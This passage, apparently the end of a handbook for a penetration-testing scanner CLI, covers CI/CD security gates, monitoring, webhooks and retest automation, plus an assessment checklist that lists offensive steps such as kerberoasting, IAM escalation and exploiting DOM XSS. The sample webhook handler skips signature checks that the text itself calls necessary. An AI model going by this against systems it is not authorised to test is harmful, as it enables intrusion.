          REGRESSIONS=$(jq '.findings | map(select(.status=="regressed")) | length' scan_results.json)
          if [ "$REGRESSIONS" -gt 0 ]; then
            echo "::warning::Found $REGRESSIONS regressed findings"
          fi
      
      - name: Upload scan artifacts
        uses: actions/upload-artifact@v4
        with:
          name: security-scan-results
          path: |
            scan_results.json
            reports/
      
      - name: Post results to PR
        if: always()
        uses: actions/github-script@v7
        with:
          script: |
            const fs = require('fs');
            const results = JSON.parse(fs.readFileSync('scan_results.json', 'utf8'));
            const summary = `## Security Scan Results
            - **Critical**: ${results.summary.critical}
            - **High**: ${results.summary.high}
            - **Medium**: ${results.summary.medium}
            - **Low**: ${results.summary.low}
            - **New**: ${results.summary.new_findings}
            - **Regressed**: ${results.summary.regressed}`;
            github.rest.issues.createComment({
              issue_number: context.issue.number,
              owner: context.repo.owner,
              repo: context.repo.repo,
              body: summary
            });
```

### GitLab CI Security Gate

```yaml
# .gitlab-ci.yml
security_gate:
  stage: security
  image: enumerator/cli:latest
  variables:
    ENUMERATOR_DB: $ENUMERATOR_DB
    AUTH_PROFILE: $AUTH_PROFILE
  script:
    - enumerator config db set --path $ENUMERATOR_DB
    - enumerator config auth import --profile $AUTH_PROFILE
    - enumerator tasks execute --id regression-incremental --db $ENUMERATOR_DB
    - |
      CRITICAL=$(enumerator findings list --program 1 --status new --severity critical --db $ENUMERATOR_DB --format json | jq length)
      if [ "$CRITICAL" -gt 0 ]; then
        echo "Security gate failed: $CRITICAL critical findings"
        exit 1
      fi
  artifacts:
    reports:
      sast: reports/sast.json
    paths:
      - reports/
    expire_in: 30 days
  only:
    - merge_requests
    - main
```

### Jenkins Pipeline

```groovy
// Jenkinsfile
pipeline {
    agent any
    stages {
        stage('Security Scan') {
            steps {
                sh '''
                    enumerator tasks execute --id regression-incremental \
                      --params "target=${STAGING_URL},build=${BUILD_NUMBER}" \
                      --db ${ENUMERATOR_DB}
                '''
            }
        }
        stage('Security Gate') {
            steps {
                script {
                    def critical = sh(
                        script: "enumerator findings list --program 1 --status new --severity critical --db ${ENUMERATOR_DB} --format json | jq length",
                        returnStdout: true
                    ).trim()
                    if (critical.toInteger() > 0) {
                        error "Security gate failed: ${critical} critical findings"
                    }
                }
            }
        }
    }
    post {
        always {
            archiveArtifacts artifacts: 'reports/**/*', fingerprint: true
        }
    }
}
```

---

## 13.5 Continuous Monitoring

### Set Up Monitoring Rules

```bash
# Alert on new critical findings
enumerator monitor create --name "critical-findings-alert" \
  --type finding \
  --condition 'severity="critical" AND status="new"' \
  --frequency "5m" \
  --actions '["slack:#security-alerts", "email:security@corp.com", "pagerduty:security-team"]' \
  --db scanner.db

# Alert on regressed findings
enumerator monitor create --name "regression-alert" \
  --type finding \
  --condition 'status="regressed"' \
  --frequency "1h" \
  --actions '["slack:#security-alerts", "jira:SEC-{{id}}"]' \
  --db scanner.db

# Alert on asset changes
enumerator monitor create --name "new-asset-alert" \
  --type asset \
  --condition 'new=true' \
  --frequency "15m" \
  --actions '["slack:#asset-tracking"]' \
  --db scanner.db

# Alert on certificate expiry
enumerator monitor create --name "cert-expiry-alert" \
  --type certificate \
  --condition 'expiry_days < 30' \
  --frequency "1d" \
  --actions '["email:infra@corp.com", "slack:#infra-alerts"]' \
  --db scanner.db
```

### Monitor Dashboard

```bash
enumerator monitor dashboard --db scanner.db
```

Output:
```
[green]Monitoring dashboard[/green]
  Active rules: 12
  Last check: 2024-01-15 14:23:12
  
  ALERTS (last 24h):
    ðŸ”´ 2024-01-15 10:15 - Critical finding: S3 bucket public (asset: examplecorp-new-bucket)
    ðŸŸ¡ 2024-01-15 09:30 - Regression: BlueKeep on DC02 (was patched)
    ðŸŸ¢ 2024-01-15 08:00 - New asset: api.v3.examplecorp.com (subdomain)
    ðŸ”µ 2024-01-14 22:00 - Cert expiry: *.examplecorp.com (15 days)
  
  RULE STATUS:
    critical-findings-alert:     ACTIVE (last: 10:15, 0 false positives)
    regression-alert:            ACTIVE (last: 09:30, 1 true positive)
    new-asset-alert:             ACTIVE (last: 08:00, 3 new assets)
    cert-expiry-alert:           ACTIVE (last: 22:00, 2 certs < 30d)
    cloud-drift-alert:           ACTIVE (no changes)
    network-segmentation-alert:  ACTIVE (no changes)
```

---

## 13.6 Webhook-Driven Automation

### Configure Webhooks

```bash
# GitHub push â†’ incremental scan
enumerator webhook create --name "github-push-scan" \
  --source github \
  --events "push,merge" \
  --filter 'ref=="main" OR ref=="develop"' \
  --action 'tasks.execute' \
  --params '{"task": "regression-incremental", "params": {"commit": "{{commit_sha}}"}}' \
  --db scanner.db

# Jira ticket closed â†’ validation scan
enumerator webhook create --name "jira-validation" \
  --source jira \
  --events "issue_updated" \
  --filter 'status=="Done" AND labels.contains("security")' \
  --action 'tasks.execute' \
  --params '{"task": "validation-scan", "params": {"finding_id": "{{issue_key}}"}}' \
  --db scanner.db

# New subdomain discovered â†’ passive recon
enumerator webhook create --name "new-subdomain-recon" \
  --source enumerator \
  --events "asset.created" \
  --filter 'type=="subdomain"' \
  --action 'tasks.execute' \
  --params '{"task": "passive-recon", "params": {"target": "{{asset.name}}"}}' \
  --db scanner.db
```

### Custom Webhook Handler

```python
# webhook_handler.py - Flask app for custom logic
from flask import Flask, request, jsonify
import subprocess

app = Flask(__name__)

@app.route('/webhook/enumerator', methods=['POST'])
def handle_webhook():
    payload = request.json
    event = payload.get('event')
    data = payload.get('data')
    
    if event == 'finding.created':
        # Auto-assign based on category
        category = data.get('category')
        assignee_map = {
            'cloud': 'cloud-team@corp.com',
            'network': 'net-team@corp.com',
            'web': 'appsec-team@corp.com',
            'client': 'appsec-team@corp.com',
        }
        assignee = assignee_map.get(category, 'security@corp.com')
        
        # Update finding
        subprocess.run([
            'enumerator', 'findings', 'update',
            '--id', str(data['id']),
            '--assignee', assignee,
            '--db', 'scanner.db'
        ])
    
    elif event == 'scan.completed':
        # Check for critical findings
        critical_count = data.get('summary', {}).get('critical', 0)
        if critical_count > 0:
            # Send to incident response
            subprocess.run([
                'enumerator', 'monitor', 'trigger',
                '--name', 'incident-response',
                '--params', f'{{"scan_id": "{data["scan_id"]}", "critical": {critical_count}}}'
            ])
    
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

---

## 13.7 Multi-Team Collaboration

### Team Workspaces

```bash
# Create team workspace
enumerator team create --name "appsec" \
  --program 1 \
  --members "alice,bob,charlie" \
  --permissions "findings:read,write,reports:read,write,tasks:execute"

enumerator team create --name "cloudsec" \
  --program 1 \
  --members "diana,eve" \
  --permissions "findings:read,write,reports:read,cloud:read,write"

enumerator team create --name "netsec" \
  --program 1 \
  --members "frank,grace" \
  --permissions "findings:read,write,reports:read,network:read,write"
```

### Finding Assignment Rules

```bash
# Auto-assign by category
enumerator team assignment-rule create \
  --team appsec \
  --condition 'category IN ("auth","authz","xss","sqli","csp","dom-xss")' \
  --priority high

enumerator team assignment-rule create \
  --team cloudsec \
  --condition 'category IN ("cloud-native","s3","iam","lambda","eks")' \
  --priority high

enumerator team assignment-rule create \
  --team netsec \
  --condition 'category IN ("smb","ad","network","vuln")' \
  --priority high
```

### Shared Evidence & Notes

```bash
# Add team note to finding
enumerator findings note --id 42 \
  --team cloudsec \
  --text "Investigating if this role is used by autoscaling group. Need to check launch templates." \
  --db scanner.db

# Share evidence with team
enumerator findings evidence --id 42 \
  --type note \
  --content "CloudTrail shows role used by ASG: examplecorp-asg-web" \
  --team cloudsec \
  --db scanner.db
```

---

## 13.8 Automated Retest & Validation

### Retest Workflow

```bash
# Create validation task from remediation tracker
enumerator tasks create --name "validation-retest" \
  --type validation \
  --config '{
    "source": "jira",
    "query": "project=SEC AND status=Done AND labels=security",
    "for_each": {
      "task": "validate-finding",
      "params": {"finding_id": "{{issue_key}}"}
    }
  }' \
  --db scanner.db
```

### Validation Task

```bash
enumerator tasks create --name "validate-finding" \
  --type validation \
  --config '{
    "steps": [
      {"name": "reproduce", "command": "reproduce-finding --id {{finding_id}}"},
      {"name": "verify_fix", "command": "verify-fix --id {{finding_id}}"},
      {"name": "update_status", "command": "findings.update --id {{finding_id}} --status verified"},
      {"name": "close_ticket", "command": "jira.transition --issue {{finding_id}} --status Done"}
    ],
    "on_failure": {
      "command": "findings.update --id {{finding_id}} --status reopened",
      "notify": ["assignee", "slack:#security-retest"]
    }
  }' \
  --db scanner.db
```

---

## 13.9 Complete Automation Workflow

```bash
#!/bin/bash
# automation_setup.sh

PROGRAM=1
DB=scanner.db
COORDINATOR=https://enum-coordinator.corp.com

echo "[+] Setting up task library..."
enumerator tasks create --name "regression-full" --type security-scan --config @tasks/regression-full.json --db $DB
enumerator tasks create --name "regression-quick" --type security-scan --config @tasks/regression-quick.json --db $DB
enumerator tasks create --name "regression-incremental" --type security-scan --config @tasks/regression-incremental.json --db $DB
enumerator tasks create --name "validation-retest" --type validation --config @tasks/validation-retest.json --db $DB

echo "[+] Scheduling recurring scans..."
enumerator tasks schedule --id regression-full --cron "0 2 * * 0" --db $DB
enumerator tasks schedule --id regression-quick --cron "0 6 * * *" --db $DB

echo "[+] Registering distributed workers..."
# Run on each worker:
# enumerator distributed worker register --coordinator $COORDINATOR --token $WORKER_TOKEN --capabilities "..."

echo "[+] Setting up CI/CD gates..."
# Configure GitHub Actions / GitLab CI / Jenkins per Chapter 13.4

echo "[+] Creating monitoring rules..."
enumerator monitor create --name "critical-findings-alert" --type finding --condition 'severity="critical" AND status="new"' --frequency "5m" --actions '["slack:#security-alerts"]' --db $DB
enumerator monitor create --name "regression-alert" --type finding --condition 'status="regressed"' --frequency "1h" --actions '["slack:#security-alerts"]' --db $DB
enumerator monitor create --name "new-asset-alert" --type asset --condition 'new=true' --frequency "15m" --actions '["slack:#asset-tracking"]' --db $DB

echo "[+] Configuring webhooks..."
enumerator webhook create --name "github-push-scan" --source github --events "push" --action 'tasks.execute' --params '{"task": "regression-incremental"}' --db $DB
enumerator webhook create --name "jira-validation" --source jira --events "issue_updated" --filter 'status=="Done"' --action 'tasks.execute' --params '{"task": "validation-retest"}' --db $DB

echo "[+] Setting up team workspaces..."
enumerator team create --name "appsec" --program $PROGRAM --members "alice,bob" --permissions "findings:rw,reports:rw,tasks:exec"
enumerator team create --name "cloudsec" --program $PROGRAM --members "diana,eve" --permissions "findings:rw,reports:rw,cloud:rw"
enumerator team create --name "netsec" --program $PROGRAM --members "frank,grace" --permissions "findings:rw,reports:rw,network:rw"

echo "[+] Automation setup complete!"
```

---

## 13.10 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Start with **incremental scans in CI/CD**, full scans scheduled.

> **âš¡ Pro Tip**: Distributed workers **need network access** to targets. Plan VPC peering.

> **âš¡ Pro Tip**: Monitoring rules **tune frequency** - critical=5m, assets=15m, certs=1d.

> **âš ï¸ Gotcha**: Task parameters **use Jinja2** - escape in shell scripts.

> **âš ï¸ Gotcha**: Worker registration **requires coordinator URL** accessible from workers.

> **âš ï¸ Gotcha**: CI/CD gates **fail fast** - only block on critical, warn on high.

> **âš ï¸ Gotcha**: Webhook secrets **must be validated** - verify signatures.

> **âš ï¸ Gotcha**: Team permissions **are additive** - most permissive wins.

> **âš ï¸ Gotcha**: Validation tasks **need reproduction steps** - document in finding.

> **ðŸ”— Full Circle**: Automation feeds back to Chapter 1:
> - New assets â†’ recon config updates
> - New findings â†’ auth profile updates
> - Regressions â†’ scope rule updates
> - Drift alerts â†’ fingerprint updates
> - Team feedback â†’ program/team structure


---

# Appendix A: Command Reference

## Complete CLI Command Index

| Command | Chapter | Description |
|---------|---------|-------------|
| `enumerator config` | 1 | Configuration management |
| `enumerator program` | 1 | Program/team management |
| `enumerator auth` | 1 | Auth profiles |
| `enumerator scope` | 1 | Scope rules |
| `enumerator fingerprint` | 1 | Tech fingerprints |
| `enumerator recon passive` | 2 | Passive reconnaissance |
| `enumerator recon active` | 3 | Active reconnaissance |
| `enumerator crawl` | 4 | Web crawling |
| `enumerator js` | 4 | JavaScript analysis |
| `enumerator api` | 4 | API discovery |
| `enumerator clientside` | 6 | Client-side testing |
| `enumerator security` | 5 | Vulnerability scanning |
| `enumerator vuln` | 5 | Specialized vuln scans |
| `enumerator parameters` | 5 | Parameter analysis |
| `enumerator graphql` | 5 | GraphQL security |
| `enumerator validate` | 5 | Finding validation |
| `enumerator browser` | 8 | Browser automation |
| `enumerator tasks` | 13 | Task automation |
| `enumerator distributed` | 13 | Distributed scanning |
| `enumerator monitor` | 13 | Continuous monitoring |
| `enumerator findings` | 12 | Finding management |
| `enumerator reports` | 12 | Report generation |
| `enumerator graph` | 11 | Asset graph/attack paths |
| `enumerator intel` | 11 | Intelligence correlation |
| `enumerator cloud` | 10 | Cloud assessment |
| `enumerator oob` | 10 | Out-of-band testing |
| `enumerator network` | 9 | Network/infrastructure |

---

# Appendix B: Assessment Phase Checklist

## Phase 1: Configuration (Day 1)
- [ ] Database initialized
- [ ] Program created with scope
- [ ] Team members added
- [ ] Auth profiles configured (SSO, API keys, MFA)
- [ ] Scope rules defined (include/exclude)
- [ ] Fingerprints customized
- [ ] Environment variables set
- [ ] Multi-tenant isolation verified

## Phase 2: Passive Recon (Day 1-2)
- [ ] Passive DNS/SSL/CT collected
- [ ] Cloud assets enumerated
- [ ] DNS/WHOIS harvested
- [ ] Targets & applications mapped
- [ ] Certificate analysis complete
- [ ] Infrastructure mapped
- [ ] Passive crawl done
- [ ] API endpoints discovered
- [ ] Graph neighbors explored
- [ ] Baseline diff saved

## Phase 3: Active Recon (Day 2-3)
- [ ] Network discovery complete
- [ ] Port scanning done
- [ ] Service enumeration
- [ ] OS fingerprinting
- [ ] HTTP endpoint mapping
- [ ] Technology detection
- [ ] Asset inventory updated
- [ ] TLS analysis complete

## Phase 4: Web App Mapping (Day 3-4)
- [ ] Authenticated crawl complete
- [ ] JavaScript analysis done
- [ ] API endpoints cataloged
- [ ] Client-side surface mapped:
  - [ ] CSP analyzed
  - [ ] Prototype pollution sinks
  - [ ] DOM XSS sources/sinks
  - [ ] PostMessage handlers
  - [ ] Template injection points
  - [ ] Storage inventoried
  - [ ] Service Workers checked
  - [ ] WASM modules analyzed
  - [ ] Web Workers mapped

## Phase 5: Vulnerability Scanning (Day 3-5)
- [ ] All 35 security checks run
- [ ] Dedicated takeover scan
- [ ] Parameter injection testing
- [ ] GraphQL security tested
- [ ] Validation (3x repeats) complete
- [ ] False positives removed

## Phase 6: Client-Side Testing (Day 4-5)
- [ ] Full clientside scan
- [ ] CSP bypasses verified
- [ ] Prototype pollution exploited
- [ ] DOM XSS confirmed (browser)
- [ ] PostMessage exploits working
- [ ] Template injection PoCs
- [ ] Storage data classified
- [ ] SW/WASM/Workers assessed

## Phase 7: Business Logic (Day 5-7)
- [ ] Workflow bypasses tested
- [ ] Race conditions exploited
- [ ] IDOR/BOLA chains built
- [ ] State manipulation tested
- [ ] Business constraints bypassed
- [ ] Supply chain analyzed
- [ ] API abuse demonstrated
- [ ] Feature misuse shown

## Phase 8: Browser Automation (Day 5-7)
- [ ] Authenticated browser scan
- [ ] SPA routes mapped
- [ ] DOM XSS dynamically confirmed
- [ ] Form fuzzing complete
- [ ] HAR captured & analyzed
- [ ] WebSocket traffic analyzed
- [ ] Screenshots collected
- [ ] Custom scripts run

## Phase 9: Network/Infra (Day 6-8)
- [ ] Host discovery complete
- [ ] Port scanning done
- [ ] Service versions identified
- [ ] OS fingerprinting
- [ ] Vulnerability scan
- [ ] Segmentation analyzed
- [ ] SMB/AD enumerated
- [ ] Kerberoasting done
- [ ] SNMP enumerated
- [ ] Lateral paths mapped

## Phase 10: Cloud/OOB (Day 7-9)
- [ ] AWS/Azure/GCP assessed
- [ ] IAM escalation paths found
- [ ] S3 buckets audited
- [ ] Lambda functions reviewed
- [ ] EKS/K8s security checked
- [ ] OOB server running
- [ ] SSRF/XXE confirmed via OOB
- [ ] Cloud-to-on-prem paths mapped

## Phase 11: Intelligence (Day 8-10)
- [ ] Asset graph built
- [ ] Crown jewels defined
- [ ] Attack paths computed
- [ ] Findings clustered
- [ ] MITRE ATT&CK mapped
- [ ] Risk scores calculated
- [ ] Differential analysis done
- [ ] Executive narrative drafted

## Phase 12: Reporting (Day 9-11)
- [ ] All findings validated
- [ ] Technical report generated
- [ ] Executive summary written
- [ ] Remediation tracker created
- [ ] Evidence package collected
- [ ] Evidence sanitized
- [ ] Presentation slides built
- [ ] Tickets synced (Jira/GitHub)

## Phase 13: Automation (Ongoing)
- [ ] Regression tasks created
- [ ] Scheduled scans configured
- [ ] Distributed workers registered
- [ ] CI/CD gates implemented
- [ ] Monitoring rules active
- [ ] Webhooks configured
- [ ] Team workspaces set up
- [ ] Retest automation ready

---

# Appendix C: Risk Scoring Model

The composite risk score (0-10) combines:

```
Risk = (CVSS Ã— 0.3) + (Exploitability Ã— 0.25) + (Impact Ã— 0.25) + (Blast_Radius Ã— 0.2)
```

| Factor | Range | Description |
|--------|-------|-------------|
| CVSS | 0-10 | Base CVSS 3.1 score |
| Exploitability | 0-1 | 1.0 = trivial, 0.5 = moderate, 0.1 = theoretical |
| Impact | 0-10 | Business impact if exploited |
| Blast Radius | 0-100% | % of environment affected |

### Score Bands

| Score | Rating | SLA |
|-------|--------|-----|
| 9.0-10 | CRITICAL | 24 hours |
| 7.0-8.9 | HIGH | 72 hours |
| 4.0-6.9 | MEDIUM | 30 days |
| 0.1-3.9 | LOW | 90 days |

---

# Appendix D: MITRE ATT&CK Coverage Checklist

Verify coverage across tactics:

- [ ] **Initial Access** (TA0001): Public apps, phishing, supply chain
- [ ] **Execution** (TA0002): Scripting, APIs, containers, serverless
- [ ] **Persistence** (TA0003): Accounts, tokens, serverless, K8s
- [ ] **Privilege Escalation** (TA0004): IAM, AD, kernel, containers
- [ ] **Defense Evasion** (TA0005): Logging, AV, forensic, cloudtrail
- [ ] **Credential Access** (TA0006): Dumping, kerberoasting, metadata
- [ ] **Discovery** (TA0007): Network, cloud, AD, K8s, API
- [ ] **Lateral Movement** (TA0008): SMB, SSH, WinRM, K8s, cloud
- [ ] **Collection** (TA0009): Data, screenshots, logs, secrets
- [ ] **Command & Control** (TA0011): DNS, HTTP, cloud APIs
- [ ] **Exfiltration** (TA0010): OOB, cloud storage, email
- [ ] **Impact** (TA0040): Destruction, encryption, DoS

---

*End of Handbook*
